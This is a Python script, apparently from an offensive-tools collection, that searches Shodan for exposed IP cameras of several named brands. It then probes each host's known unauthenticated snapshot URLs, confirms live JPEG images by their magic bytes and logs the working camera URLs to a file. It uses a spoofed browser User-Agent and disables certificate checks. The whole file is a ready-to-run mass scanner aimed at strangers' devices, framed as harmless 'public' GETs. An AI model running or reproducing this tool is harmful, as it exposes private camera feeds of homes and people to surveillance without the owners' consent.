#!/usr/bin/env python3
#
# camshots.py
# Search SHODAN for exposed IP cameras and probe the unauthenticated snapshot
# paths that serve their images.
#
# Shodan's has_screenshot:true index is mostly RDP and VNC desktops, but it
# also carries the camera families: Hikvision IP Camera (2,826 hosts),
# uc-httpd (632, Hikvision OEM boards), D-Link/Airlink IP webcam (607), Boa
# Web Server (539, the Netwave camera family) and thttpd (128, some cameras).
#
# This script probes the classic snapshot paths per family and confirms a hit
# by the JPEG magic bytes (FF D8 FF), so login pages and 404 HTML are never
# mistaken for images. Confirmed URLs go to cfg/camshots.cfg; the images are
# not downloaded.
#
# Paths are read-only GETs of the camera's own public snapshot endpoint —
# the same view anyone with the URL gets. No settings are changed.
#
# Author: random_robbie

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from common import get_api_key, http_url, open_output

import shodan
import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Configuration
API_KEY = ""
API_KEY = get_api_key(API_KEY)

# Family name -> Shodan query, then the snapshot paths to probe for it.
FAMILIES = [
    ("Hikvision IP Camera", 'product:"Hikvision IP Camera" has_screenshot:true',
     ["/onvif-http/snapshot?branch=0", "/webcapture.jpg?command=snap&channel=1", "/tmpfs/snap.jpg", "/tmpfs/auto.jpg"]),
    ("uc-httpd (Hikvision OEM)", 'product:"uc-httpd" has_screenshot:true',
     ["/onvif-http/snapshot?branch=0", "/webcapture.jpg?command=snap&channel=1", "/tmpfs/snap.jpg", "/tmpfs/auto.jpg"]),
    ("D-Link/Airlink IP webcam", 'product:"D-Link/Airlink IP webcam http config" has_screenshot:true',
     ["/image/jpeg.cgi", "/snapshot.jpg", "/snap.jpg", "/videostream.cgi"]),
    ("Boa (Netwave family)", 'product:"Boa Web Server" has_screenshot:true',
     ["/snapshot.jpg", "/snap.jpg", "/shot.jpg", "/webcapture.jpg?command=snap&channel=1"]),
    ("thttpd cameras", 'product:"thttpd" has_screenshot:true',
     ["/snapshot.jpg", "/snap.jpg", "/shot.jpg", "/image/jpeg.cgi", "/tmpfs/snap.jpg"]),
]
JPEG_MAGIC = b"\xff\xd8\xff"
session = requests.Session()


def scheme_for(service):
    return "https" if service.get('ssl') or str(service['port']) in ("443", "8443") else "http"


def iter_hits(api, query, max_pages):
    """Yield every Shodan banner matching the query, up to max_pages pages."""
    page = 1
    while page <= max_pages:
        result = api.search(query, page=page)
        if not result.get('matches'):
            return
        for service in result['matches']:
            yield service
        if len(result['matches']) < 100:
            return
        page += 1


def grab_file(IP, PORT, SCHEME, FAMILY, PATHS):
    """Probe the snapshot paths and log each one that returns a real JPEG."""
    print("[*] Testing: " + IP + " on Port: " + PORT + " (" + FAMILY + ")[*]\n")
    base = http_url(IP, PORT, scheme=SCHEME)
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "Connection": "close",
    }
    hits = 0
    try:
        for path in PATHS:
            response = session.get(base + path, headers=headers, timeout=15, verify=False)
            if response.status_code == 200 and response.content[:3] == JPEG_MAGIC:
                text_file = open_output("cfg/camshots.cfg", "a")
                text_file.write(base + path + "\n")
                text_file.close()
                hits += 1
                print("[*] Snapshot exposed without auth... Found [*]\n")
                print("[*] " + base + path + " -> " + str(len(response.content)) + " bytes JPEG\n")
        if not hits:
            print("[*] Not Vulnerable [*]\n ")
    except KeyboardInterrupt:
        print("Ctrl-c pressed ...")
        sys.exit(1)
    except Exception as e:
        print(e)
        print("[*] Nothing Found on IP: " + IP + " [*]\n")


def main():
    parser = argparse.ArgumentParser(description="Probe unauthenticated snapshot paths on Shodan-found cameras")
    parser.add_argument("--pages", type=int, default=20,
                        help="Shodan pages per family, 100 results each (default: %(default)s)")
    args = parser.parse_args()

    api = shodan.Shodan(API_KEY)
    seen = set()
    for family, query, paths in FAMILIES:
        print("[*] Searching: " + family + " [*]\n")
        for service in iter_hits(api, query, args.pages):
            ip = service['ip_str']
            port = str(service['port'])
            if (ip, port) in seen:
                continue
            seen.add((ip, port))
            grab_file(ip, port, scheme_for(service), family, paths)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("Ctrl-c pressed ...")
        sys.exit(1)
    except Exception as e:
        print('Error: %s' % e)
        sys.exit(1)
